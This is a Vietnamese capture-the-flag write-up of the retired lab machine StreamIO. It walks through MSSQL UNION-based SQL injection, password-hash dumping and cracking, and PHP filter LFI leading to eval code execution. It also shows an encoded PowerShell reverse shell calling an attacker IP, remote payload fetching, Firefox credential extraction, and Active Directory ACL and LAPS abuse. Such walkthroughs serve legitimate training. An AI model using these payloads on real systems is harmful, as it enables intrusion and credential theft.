# StreamIO

- **Loại:** Machine
- **OS:** Windows
- **Độ khó:** Medium
- **Trạng thái:** Retired

## Tóm tắt (Attack Path)

`Nmap + ffuf (watch.streamio.htb & streamio.htb)` → `SQL Injection (MSSQL UNION SELECT dump users)` → `Crack hash & đăng nhập admin (php://filter LFI + eval RCE qua master.php)` → `Reverse Shell` → `Dump STREAMIO_BACKUP & Firefox formhistory.sqlite (firepwd → JDgodd)` → `PowerView (WriteOwner → GenericAll trên CORE STAFF → Đọc LAPS password DC$)` → `Administrator`

---

# 1. Reconnaissance
## 1.1 Nmap

Quét cổng và dịch vụ trên máy mục tiêu:

```
sudo nmap -sC -sV -oA nmap/streamio 10.129.6.180
```
![step-01](images/step-01.png)

## 1.2 Fuzzing đường dẫn với ffuf
```
ffuf -w ~/Desktop/SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u https://watch.streamio.htb/FUZZ -e .php -fc 404 -ic -k
```
![step-02](images/step-02.png)

```
ffuf -w ~/Desktop/SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u https://streamio.htb/FUZZ -e .php -fc 404 -ic -k 
```
![step-03](images/step-03.png)

# 2. Initial Access
## 2.1 SQL Injection (MSSQL)
``` sql
'; --
```
![step-04](images/step-04.png)

``` SQL
-1' UNION SELECT 1,2,3,4;-- -
-1' UNION SELECT 1,2,3,4,5;-- -
-1' UNION SELECT 1,2,3,4,5,6;-- -

```
![step-05](images/step-05.png)

```
-1' UNION SELECT 1,@@version,3,4,5,6;-- -
```
![step-06](images/step-06.png)

```
-11' union select 1, DB_NAME(), 3, 4, 5, 6;-- -
```
![step-07](images/step-07.png)


```
-1' union select 1, STRING_AGG(table_name, ', '), 3, 4, 5, 6 from information_schema.tables where table_type='BASE TABLE';-- -
```
![step-08](images/step-08.png)


```
-11' union select 1, STRING_AGG(column_name, ', '), 3, 4, 5, 6 from information_schema.columns where table_name='users';-- -
```
![step-09](images/step-09.png)

```
-1' union select 1, STRING_AGG(username + ':' + password, ' , '), 3, 4, 5, 6 from users;-- -
```
![step-10](images/step-10.png)
```

admin :665a50ac9eaa781e4f7f04199db97a11
Alexendra :1c2b3d8270321140e5153f6637d3ee53
Austin :0049ac57646627b8d7aeaccf8b6a936f
Barbra :3961548825e3e21df5646cafe11c6c76
Barry :54c88b2dbd7b1a84012fabc1a4c73415
Baxter :22ee218331afd081b0dcd8115284bae3
Bruno :2a4e2cf22dd8fcb45adcb91be1e22ae8
Carmon :35394484d89fcfdb3c5e447fe749d213
Clara :ef8f3d30a856cf166fb8215aca93e9ff
Diablo :ec33265e5fc8c2f1b0c137bb7b3632b5
Garfield :8097cedd612cc37c29db152b6e9edbd3
Gloria :0cfaaaafb559f081df2befbe66686de0
James :c660060492d9edcaa8332d89c99c9239
Juliette :6dcd87740abb64edfa36d170f0d5450d
Lauren :08344b85b329d7efd611b7a7743e8a09
Lenord :ee0b8a0937abd60c2882eacb2f8dc49f
Lucifer :7df45a9e3de3863807c026ba48e55fb3
Michelle :b83439b16f844bd6ffe35c02fe21b3c0
Oliver :fd78db29173a5cf701bd69027cb9bf6b
Robert :f03b910e2bd0313a23fdd7575f34a694
Robin :dc332fb5576e9631c9dae83f194f8e70
Sabrina :f87d3c0d6c8fd686aacc6627f1f493a5
Samantha :083ffae904143c4796e464dac33c1f7d
Stan :384463526d288edcc95fc3701e523bc7
Thane :3577c47eb1e12c8ba021611e1280753c
Theodore :925e5408ecb67aea449373d668b7359e
Victor :bf55e15b119860a6e6b5a164377da719
Victoria :b22abb47a02b52d5dfa27fb0b534f693
William :d62be0dc82071bccc1322d64ec5b6c51
yoshihide :b779ba15cedfd22a023c4d8bcf5f2332
```

![step-11](images/step-11.png)
![step-12](images/step-12.png)

```
admin:paddpadd 
Barry:$hadoW 
Bruno:$monique$1991$ 
Clara:%$clara 
Juliette:$3xybitch 
Lauren:##123a8j8w5123## 
Lenord:physics69i 
Michelle:!?Love?!123 
Sabrina:!!sabrina$ 
Thane:highschoolmusical 
Victoria:!5psycho8! 
yoshihide:66boysandgirls..
```

![step-13](images/step-13.png)

=> yoshihide:66boysandgirls..
![step-14](images/step-14.png)

```
ffuf -c -b "PHPSESSID=74h59nbbkd7fu5pk12s7nf8nb2" \ 
  -u 'https://streamio.htb/admin/?FUZZ=index.php' \
  -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt \
  -fs 1678

```
![step-15](images/step-15.png)


```
 ffuf -c -b "PHPSESSID=74h59nbbkd7fu5pk12s7nf8nb2" \
  -u 'https://streamio.htb/admin/?debug=FUZZ' \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt \
  -fs 1712
```
![step-16](images/step-16.png)

lấy source master.php
```
curl -k -b "PHPSESSID=74h59nbbkd7fu5pk12s7nf8nb2" \
  "https://streamio.htb/admin/?debug=php://filter/convert.base64-encode/resource=master.php"
```

```
echo "mã" | base64 -d
```

``` php

<br><hr><br>
<form method="POST">
<input name="include" hidden>
</form>
<?php
if(isset($_POST['include']))
{
if($_POST['include'] !== "index.php" ) 
eval(file_get_contents($_POST['include']));
else
echo(" ---- ERROR ---- ");
}
?>                                                                                 

```
lấy source index.php
```
curl -k -b "PHPSESSID=74h59nbbkd7fu5pk12s7nf8nb2" \
  "https://streamio.htb/admin/?debug=php://filter/convert.base64-encode/resource=index.php" 
```
![step-17](images/step-17.png)
```
$connection = array("Database"=>"STREAMIO", "UID" => "db_admin", "PWD" => 'B1@hx31234567890');

```
## 2.2 Reverse Shell qua `master.php`
![step-18](images/step-18.png)

``` shell.txt
system('powershell -nop -w hidden -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACcAMQAwAC4AMQAwAC4AMQA1AC4AOAAwACcALAA0ADQANAA0ACkAOwAkAHMAdAByAGUAYQBtACAAPQAgACQAYwBsAGkAZQBuAHQALgBHAGUAdABTAHQAcgBlAGEAbQAoACkAOwBbAGIAeQB0AGUAWwBdAF0AJABiAHkAdABlAHMAIAA9ACAAMAAuAC4ANgA1ADUAMwA1AHwAJQB7ADAAfQA7AHcAaABpAGwAZQAoACgAJABpACAAPQAgACQAcwB0AHIAZQBhAG0ALgBSAGUAYQBkACgAJABiAHkAdABlAHMALAAgADAALAAgACQAYgB5AHQAZQBzAC4ATABlAG4AZwB0AGgAKQApACAALQBuAGUAIAAwACkAewA7ACQAZABhAHQAYQAgAD0AIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAAtAFQAeQBwAGUATgBhAG0AZQAgAFMAeQBzAHQAZQBtAC4AVABlAHgAdAAuAEEAUwBDAEkASQBFAG4AYwBvAGQAaQBuAGcAKQAuAEcAZQB0AFMAdAByAGkAbgBnACgAJABiAHkAdABlAHMALAAwACwAIAAkAGkAKQA7ACQAcwBlAG4AZABiAGEAYwBrACAAPQAgACgAaQBlAHgAIAAkAGQAYQB0AGEAIAAyAD4AJgAxACAAfAAgAE8AdQB0AC0AUwB0AHIAaQBuAGcAIAApADsAJABzAGUAbgBkAGIAYQBjAGsAMgAgAD0AIAAkAHMAZQBuAGQAYgBhAGMAawAgACsAIAAnAFAAUwAgACcAIAArACAAKABwAHcAZAApAC4AUABhAHQAaAAgACsAIAAnAD4AIAAnADsAJABzAGUAbgBkAGIAeQB0AGUAIAA9ACAAKABbAHQAZQB4AHQALgBlAG4AYwBvAGQAaQBuAGcAXQA6ADoAQQBTAEMASQBJACkALgBHAGUAdABCAHkAdABlAHMAKAAkAHMAZQBuAGQAYgBhAGMAawAyACkAOwAkAHMAdAByAGUAYQBtAC4AVwByAGkAdABlACgAJABzAGUAbgBkAGIAeQB0AGUALAAwACwAJABzAGUAbgBkAGIAeQB0AGUALgBMAGUAbgBnAHQAaAApADsAJABzAHQAcgBlAGEAbQAuAEYAbAB1AHMAaAAoACkAfQA7ACQAYwBsAGkAZQBuAHQALgBDAGwAbwBzAGUAKAApAA==');
```
![step-19](images/step-19.png)

```
 curl -sk -b "PHPSESSID=74h59nbbkd7fu5pk12s7nf8nb2" \
  "https://streamio.htb/admin/?debug=master.php" \
  --data-urlencode "include=http://10.10.15.80/shell.txt"
```
![step-20](images/step-20.png)

# 3. Privilege Escalation

## 3.1 Thu thập thông tin AD & Tài khoản `nikk37`
```
Invoke-BloodHound -CollectionMethod All -NoZip -OutputDirectory C:\inetpub\temp

Compress-Archive -Path C:\inetpub\temp\*.json -DestinationPath C:\inetpub\temp\bh.zip
```
![step-21](images/step-21.png)

### 3.1.1 Truy vấn `STREAMIO_BACKUP` & Đăng nhập Evil-WinRM (`nikk37`)
```
sqcmd -U db_admin -P 'B1@hx31234567890' -Q 'USE STREAMIO_BACKUP; SELECT username,password from users;'
```
![step-22](images/step-22.png)
![step-23](images/step-23.png)
```
nikk37 get_dem_girls2@yahoo.com
```

Vì có port 5985 => có Evil-WinRM
*Evil-WinRM cho phép họ mở một phiên làm việc (shell) trên máy mục tiêu.*
```
evil-winrm -i <IP_May_Muc_Tieu> -u <Username> -p <Password>
```
evil-winrm -i streamio.htb -u nikk37 -p 'get_dem_girls2@yahoo.com'
![step-24](images/step-24.png)

```
bloodhound-python -d streamio.htb -v --zip -c All -dc streamio.htb -ns 10.129.10.30 -u nikk37 -p 'get_dem_girls2@yahoo.com'
```


![step-25](images/step-25.png)=> tìm được JDGODD@STREAMIO.HTB

```
findstr /s /i /m/ /c:"JDgodd" C:\Users\*.*
```
output:
```
C:\Users\nikk37\AppData\Roaming\Mozilla\Firefox\Profiles\br53rxeg.default-release\formhistory.sqlite
findstr.exe : FINDSTR: // ignored
    + CategoryInfo          : NotSpecified: (FINDSTR: // ignored:String) [], RemoteException
    + FullyQualifiedErrorId : NativeCommandError

```

```
findstr /s /i /m/ /c:"martin" C:\Users\*.*
```

Download formhistory.sqlite về
```
*Evil-WinRM* PS C:\Users\nikk37\AppData\Roaming\Mozilla\Firefox\Profiles\br53rxeg.default-release> download formhistory.sqlite
```
![step-26](images/step-26.png)
tool firepwd
```
git clone https://github.com/lclevy/firepwd
cd firepwd
python3 -m venv venv
source venv/bin/activate
pip install -r requirements.txt
```
![step-27](images/step-27.png)

![step-28](images/step-28.png)

```
 python3 ./firepwd.py
```
![step-29](images/step-29.png)
![step-30](images/step-30.png)
```
'admin',b'JDg0dd1s@d0p3cr3@t0r'
'nikk37',b'n1kk1sd0p3t00:)'
'yoshihide',b'paddpadd@12'
'JDgodd',b'password@12'
```

Dùng tool netexec
```
netexec smb streamio.htb -u ./firefox_user.txt -p ./firefox_pass.txt --continue-on-success
```
![step-31](images/step-31.png)
```
JDgodd:JDg0dd1s@d0p3cr3@t0r
```
Bước 0: cài tool powerView.ps1
```
iwr http://10.10.15.80/PowerView.ps1 -OutFile C:\Users\nikk37\PowerView.ps1
. C:\Users\nikk37\PowerView.ps1
```
![step-32](images/step-32.png)

Bước 1: Lợi dụng quyền `WriteOwner` để cấp quyền `GenericAll` cho tài khoản `JDgodd` trên group `CORE STAFF`
```
$pass = ConvertTo-SecureString "JDg0dd1s@d0p3cr3@t0r" -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential("streamio\JDgodd", $pass)

Add-DomainObjectAcl `
    -TargetIdentity "CORE STAFF" `
    -PrincipalIdentity "JDgodd" `
    -Credential $cred `
    -Rights All `
    -Verbose
```
hoặc:
```
$pass=ConvertTo-SecureString "JDg0dd1s@d0p3cr3@t0r" -AsPlainText -Force;$cred=New-Object System.Management.Automation.PSCredential("streamio\JDgodd",$pass);Add-DomainObjectAcl -TargetIdentity "CORE STAFF" -PrincipalIdentity "JDgodd" -Credential $cred -Rights All -Verbose
```
![step-33](images/step-33.png)

Bước 2: Thêm tài khoản `JDgodd` vào group `CORE STAFF`
Kiểm tra thành viên hiện tại của group:
```
Get-DomainGroupMember -Identity "CORE STAFF" 
```

Thêm `JDgodd` vào group `CORE STAFF`:
```
Add-DomainGroupMember -Credential $cred -Identity "CORE STAFF" -Members "JDgodd"
```
![step-34](images/step-34.png)

Bước 3: Đọc mật khẩu LAPS của máy Domain Controller
```
Get-DomainObject -Credential $cred -Identity 'DC$'
```
![step-35](images/step-35.png)
```
ms-mcs-admpwdexpirationtime   : 134292277554266633
lastlogoff                    : 12/31/1600 4:00:00 PM
ms-mcs-admpwd                 : .j}6U,8pnN+5!2
```

```
evil-winrm -u 'Administrator' -p '.j}6U,8pnN+5!2' -i streamio.htb
```
![step-36](images/step-36.png)![step-37](images/step-37.png)
